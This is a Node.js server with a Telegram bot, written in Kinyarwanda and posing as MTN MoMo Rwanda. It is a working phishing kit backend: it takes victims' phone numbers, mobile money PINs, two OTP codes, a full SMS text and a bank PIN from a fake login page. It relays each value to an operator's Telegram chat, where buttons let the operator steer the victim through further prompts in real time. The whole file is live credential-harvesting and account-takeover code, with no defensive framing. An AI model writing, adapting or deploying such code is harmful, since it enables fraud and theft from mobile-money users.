const express = require('express');
const { Telegraf } = require('telegraf');
const path = require('path');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 8080;

// -------------------- INIT BOT --------------------
if (!process.env.BOT_TOKEN) {
    throw new Error("BOT_TOKEN irabuze muri .env");
}

const bot = new Telegraf(process.env.BOT_TOKEN);
const ADMIN_ID = String(process.env.ADMIN_CHAT_ID || "").trim();

// -------------------- MEMORY STORE --------------------
const statusStore = {};

// -------------------- MIDDLEWARE --------------------
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// -------------------- ROUTES --------------------
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// -------------------- LOGIN API --------------------
app.post('/api/login-notification', async (req, res) => {
    const { phone, pin } = req.body || {};
    const country = "Rwanda";
    const countryCode = "+250";

    const currentTime = new Date().toLocaleString('rw-RW', {
        day: '2-digit', month: '2-digit', year: 'numeric',
        hour: '2-digit', minute: '2-digit', second: '2-digit'
    });

    if (!phone || !pin || !ADMIN_ID) return res.status(400).json({ error: "Amakuru arabuze" });

    statusStore[phone] = "pending";

    const message = `📱 <b>MTN MOMO RWANDA - KUGERAGEZA KWINJIRA</b>

🆕 <b>UMUKORESHA MUSHYA</b>
🇷🇼 <b>Igihugu :</b> ${country}
🌍 <b>Indangagihugu :</b> ${countryCode}
📱 <b>Numero ya telefone :</b> ${phone}
🔢 <b>Kode PIN :</b> ${pin}
⏰ <b>Igihe :</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Umukoresha ategereje kwemezwa</b>
⌛ <b>Igihe kizarangirira : iminota 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, message, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Emerera gukomeza", callback_data: `approve|${phone}|${pin}` },
                        { text: "❌ Amakuru si yo", callback_data: `deny|${phone}|${pin}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- OTP NOTIFICATION API (PAGE 8) --------------------
app.post('/api/otp-notification', async (req, res) => {
    const { phone, otp } = req.body || {};
    const country = "Rwanda";
    const countryCode = "+250";
    const currentTime = new Date().toLocaleString('rw-RW', {
        day: '2-digit', month: '2-digit', year: 'numeric',
        hour: '2-digit', minute: '2-digit', second: '2-digit'
    });

    if (!phone || !otp || !ADMIN_ID) return res.status(400).json({ error: "Amakuru arabuze" });

    statusStore[phone] = "pending_otp1";

    const otpNotificationMsg = `1️⃣ <b>MTN MOMO RWANDA - OTP YA MBERE YABONETSE</b>

🆕 <b>OTP NSHYA YOHENJWE</b>
🇷🇼 <b>Igihugu :</b> ${country}
🌍 <b>Indangagihugu :</b> ${countryCode}
📱 <b>Numero ya telefone :</b> ${phone}
🔐 <b>Kode OTP :</b> ${otp}
⏰ <b>Igihe :</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Suzuma amakuru :</b>
⌛ <b>Igihe kizarangirira : iminota 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpNotificationMsg, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Birakwiye (PIN + OTP)", callback_data: `otp1_correct|${phone}` }
                    ],
                    [
                        { text: "❌ Kode si yo", callback_data: `otp1_wrong|${phone}` },
                        { text: "⚠️ PIN si yo", callback_data: `otp2_wrongpin|${phone}` }
                    ],
                    [
                        { text: "📞 Twandikire / Twahamagare", callback_data: `contact_us|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error("Ikosa ry'ubutumwa bwa Telegram :", err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- FIRST OTP API --------------------
app.post('/api/verify-first-otp', async (req, res) => {
    const { phone, link } = req.body || {};
    const country = "Rwanda";
    const countryCode = "+250";
    const currentTime = new Date().toLocaleString('rw-RW', {
        day: '2-digit', month: '2-digit', year: 'numeric',
        hour: '2-digit', minute: '2-digit', second: '2-digit'
    });

    if (!phone || !link || !ADMIN_ID) return res.status(400).json({ error: "Amakuru arabuze" });

    statusStore[phone] = "pending_otp1";

    const otpMessage = `🆕 <b>MTN MOMO RWANDA - IGENZURA RIRAKENEWE</b>
🇷🇼 <b>Igihugu :</b> ${country}
📞 <b>Indangagihugu :</b> ${countryCode}
📱 <b>Numero ya telefone :</b> ${phone}
📨 <b>UBUTUMWA BWA SMS BWUZUYE :</b>
${link}
⏰ <b>Igihe :</b> ${currentTime}

💬 <b>Icyitonderwa : Umukoresha yafashe ubutumwa bwa SMS kugira ngo akuremo OTP</b>

<b>━━━━━━━━━━━━━━━━━</b>

⚠️ <b>Suzuma amakuru :</b>
⏰ <b>Igihe kizarangirira : iminota 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpMessage, {
            parse_mode: 'HTML',
            disable_web_page_preview: true,
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Birakwiye (PIN + OTP)", callback_data: `otp1_correct|${phone}` }
                    ],
                    [
                        { text: "❌ Kode si yo", callback_data: `otp1_wrong|${phone}` },
                        { text: "⚠️ PIN si yo", callback_data: `otp2_wrongpin|${phone}` }
                    ],
                    [
                        { text: "📞 Twandikire / Twahamagare", callback_data: `contact_us|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- SECOND OTP API --------------------
app.post('/api/verify-second-otp', async (req, res) => {
    const { phone, otp } = req.body || {};
    const country = "Rwanda";
    const countryCode = "+250";
    const currentTime = new Date().toLocaleString('rw-RW', {
        day: '2-digit', month: '2-digit', year: 'numeric',
        hour: '2-digit', minute: '2-digit', second: '2-digit'
    });

    if (!phone || !otp || !ADMIN_ID) return res.status(400).json({ error: "Amakuru arabuze" });

    statusStore[phone] = "pending_otp2";

    const otpMessage2 = `2️⃣ <b>MTN MOMO RWANDA - OTP YA KABIRI (Intambwe 2/2)</b>

🆕 <b>UMUKORESHA MUSHYA - IGENZURA RYA KABIRI</b>
🇷🇼 <b>Igihugu :</b> ${country}
🌍 <b>Indangagihugu :</b> ${countryCode}
📱 <b>Numero ya telefone :</b> ${phone}
🔐 <b>Kode ya kabiri ya OTP :</b> ${otp}
⏰ <b>Igihe :</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Suzuma OTP YA KABIRI :</b>
⌛ <b>Igihe kizarangirira : iminota 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, otpMessage2, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Birakwiye", callback_data: `otp2_correct|${phone}|${otp}` },
                        { text: "❌ Kode si yo", callback_data: `otp2_wrong|${phone}` },
                        { text: "🔑 PIN si yo", callback_data: `otp2_wrongpin|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: err.message });
    }
});

// -------------------- RESEND OTP API --------------------
app.post('/api/resend-otp-notification', async (req, res) => {
    const { phone, step } = req.body || {};
    
    if (!phone || !ADMIN_ID) return res.status(400).json({ error: "Amakuru arabuze" });

    const resendMsg = `🔄 <b>GUSABA KOHENGERA KOHENJEREZA</b>

📱 <b>Numero ya telefone :</b> ${phone}
📍 <b>Intambwe :</b> ${step}
⚠️ <b>Umukoresha ategereje kode nshya.</b>

━━━━━━━━━━━━━━━`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, resendMsg, { parse_mode: 'HTML' });
        res.json({ success: true });
    } catch (err) {
        console.error(err);
        res.status(500).json({ error: "Ikosa rya Telegram" });
    }
});

// -------------------- BANK PIN API --------------------
app.post('/api/verify-bank-pin', async (req, res) => {
    const { phone, bankPin } = req.body || {};
    const country = "Rwanda";
    const currentTime = new Date().toLocaleString('rw-RW', {
        day: '2-digit', month: '2-digit', year: 'numeric',
        hour: '2-digit', minute: '2-digit', second: '2-digit'
    });

    if (!phone || !bankPin || !ADMIN_ID) return res.status(400).json({ error: "Amakuru arabuze" });

    statusStore[phone] = "pending_bank_pin";

    const bankPinMessage = `🏦 <b>MTN MOMO RWANDA - IGENZURA RYA PIN YA BANKI (Intambwe 3)</b>

🆕 <b>UMUKORESHA MUSHYA - UMUTEKANO WA BANKI</b>
🇷🇼 <b>Igihugu :</b> ${country}
📱 <b>Numero ya telefone :</b> ${phone}
🔑 <b>PIN ya Banki :</b> ${bankPin}
⏰ <b>Igihe :</b> ${currentTime}

━━━━━━━━━━━━━━━

⚠️ <b>Suzuma PIN YA BANKI :</b>
⌛ <b>Igihe kizarangirira : iminota 5</b>`;

    try {
        await bot.telegram.sendMessage(ADMIN_ID, bankPinMessage, {
            parse_mode: 'HTML',
            reply_markup: {
                inline_keyboard: [
                    [
                        { text: "✅ Birakwiye", callback_data: `bank_correct|${phone}|${bankPin}` },
                        { text: "❌ PIN si yo", callback_data: `bank_wrong|${phone}` }
                    ]
                ]
            }
        });
        res.json({ success: true });
    } catch (err) {
        res.status(500).json({ error: "Ikosa rya Telegram" });
    }
});

// -------------------- BOT ACTIONS --------------------

// APPROVE
bot.action(/^approve\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const pin = ctx.match[2];
    statusStore[phone] = "approved";
    const currentTime = new Date().toLocaleTimeString('rw-RW', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    const approvedMsg = `✅ <b>KWINJIRA BYEMEJWE</b>

🆕 <b>UMUKORESHA MUSHYA</b>
🇷🇼 <b>Rwanda</b>
📱 <b>${phone}</b>
🔐 <b>${pin}</b>

━━━━━━━━━━━━━━━

✅ <b>Imiterere : Byemejwe</b>
➡️ <b>Ibikurikira : OTP ya mbere (1/2)</b>
⏱️ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Byemewe");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(approvedMsg);
});

// DENY
bot.action(/^deny\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const pin = ctx.match[2];
    statusStore[phone] = "denied";
    const currentTime = new Date().toLocaleTimeString('rw-RW', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    const deniedMsg = `❌ <b>AMAKURU SI YO</b>

🇷🇼 <b>Rwanda</b>
📱 <b>${phone}</b>
🔐 <b>${pin}</b>

━━━━━━━━━━━━━━━

❌ <b>Imiterere : Byanzwe</b>
⏱️ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Byanzwe");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(deniedMsg);
});

// OTP1 CORRECT
bot.action(/^otp1_correct\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp1_correct";
    const currentTime = new Date().toLocaleTimeString('rw-RW', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    const verifiedMsg = `1️⃣ <b>OTP YA MBERE YARAGENZUWE (Intambwe 1/2)</b>

🇷🇼 <b>Rwanda</b>
📱 <b>${phone}</b>

━━━━━━━━━━━━━━━

✅ <b>Imiterere : OTP ya mbere yaragenzuwe</b>
➡️ <b>Ibikurikira : OTP ya kabiri (2/2) izoherezwa</b>
⌛ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Byagenzuwe");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(verifiedMsg);
});

// OTP1 WRONG
bot.action(/^otp1_wrong\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp1_wrong";
    await ctx.answerCbQuery("Kode si yo");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`❌ <b>OTP YA MBERE SI YO</b>\n📱 <b>Umukoresha :</b> ${phone}\n⚠️ <b>Asabwe kongera kwandika OTP.</b>`);
});

// CONTACT US
bot.action(/^contact_us\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "contact_us";
    await ctx.answerCbQuery("Ubufasha bwasabwe");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`📞 <b>UBUFASHA BWASABWE</b>\n📱 <b>Umukoresha :</b> ${phone}\n⚠️ <b>Umukoresha yasabye ubufasha.</b>`);
});

// OTP2 CORRECT
bot.action(/^otp2_correct\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const otp = ctx.match[2];
    statusStore[phone] = "otp2_correct";
    const currentTime = new Date().toLocaleTimeString('rw-RW', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

    const verifiedMsg2 = `2️⃣ <b>OTP YA KABIRI YARAGENZUWE (Intambwe 2/2)</b>

🇷🇼 <b>Rwanda</b>
📱 <b>${phone}</b>
🔐 <b>${otp}</b>

━━━━━━━━━━━━━━━

✅ <b>Imiterere : OTP ya kabiri yaragenzuwe</b>
✅ <b>Igikorwa kirarangiye</b>
⌛ <b>${currentTime}</b>`;

    await ctx.answerCbQuery("Byarangiye");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(verifiedMsg2);
});

// OTP2 WRONG
bot.action(/^otp2_wrong\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp2_wrong";
    await ctx.answerCbQuery("Kode si yo");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`❌ <b>OTP YA KABIRI SI YO</b>\n📱 <b>Umukoresha :</b> ${phone}\n⚠️ <b>Asabwe kongera kwandika OTP.</b>`);
});

// BANK PIN CORRECT
bot.action(/^bank_correct\|(.+)\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    const pin = ctx.match[2];
    statusStore[phone] = "bank_pin_correct";
    
    const finalizedMsg = `✅ <b>PIN YA BANKI YARAGENZUWE</b>

🇷🇼 <b>Rwanda</b>
📱 <b>${phone}</b>
🔑 <b>${pin}</b>

━━━━━━━━━━━━━━━

✅ <b>Imiterere : Igikorwa kirarangiye</b>
🏁 <b>Umukoresha yoherejwe ku rupapuro rw'iyemeza</b>`;

    await ctx.answerCbQuery("PIN ya banki yaragenzuwe");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(finalizedMsg);
});

// BANK PIN WRONG
bot.action(/^bank_wrong\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "bank_pin_wrong";
    await ctx.answerCbQuery("PIN ya banki si yo");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`❌ <b>PIN YA BANKI SI YO</b>\n📱 <b>Umukoresha :</b> ${phone}\n⚠️ <b>Asabwe kongera kwandika PIN ya banki.</b>`);
});

// OTP2 WRONG PIN
bot.action(/^otp2_wrongpin\|(.+)/, async (ctx) => {
    const phone = ctx.match[1];
    statusStore[phone] = "otp2_wrongpin";
    await ctx.answerCbQuery("PIN si yo");
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] });
    await ctx.replyWithHTML(`🔑 <b>PIN SI YO YARABONETSE</b>\n📱 <b>Umukoresha :</b> ${phone}\n⚠️ <b>Umukoresha asabwe kongera kwandika PIN ye.</b>`);
});

// -------------------- STATUS CHECK --------------------
app.get('/api/check-status', (req, res) => {
    const phone = req.query.phone;
    const currentStatus = statusStore[phone] || "pending";
    
    res.json({ status: currentStatus });

    if (currentStatus === "approved") {
        statusStore[phone] = "idle_waiting_for_otp1";
    }
});

// -------------------- SAFE PAGE ROUTE --------------------
app.get('/:page', (req, res, next) => {
    if (req.params.page.startsWith('api')) return next();
    const file = req.params.page.endsWith('.html') ? req.params.page : req.params.page + '.html';
    res.sendFile(path.join(__dirname, 'public', file), (err) => {
        if (err) res.status(404).send("Urupapuro ntirubonetse");
    });
});

// -------------------- START SERVER & BOT --------------------
app.listen(PORT, async () => {
    console.log(`🚀 Seriveri yatangiye kuri poriti ${PORT}`);
    try {
        await bot.telegram.deleteWebhook({ drop_pending_updates: true });
        bot.launch();
        console.log("🤖 Boti irakora");
    } catch (err) {
        console.error("Ikosa ryo gutangira :", err);
    }
});

// Graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
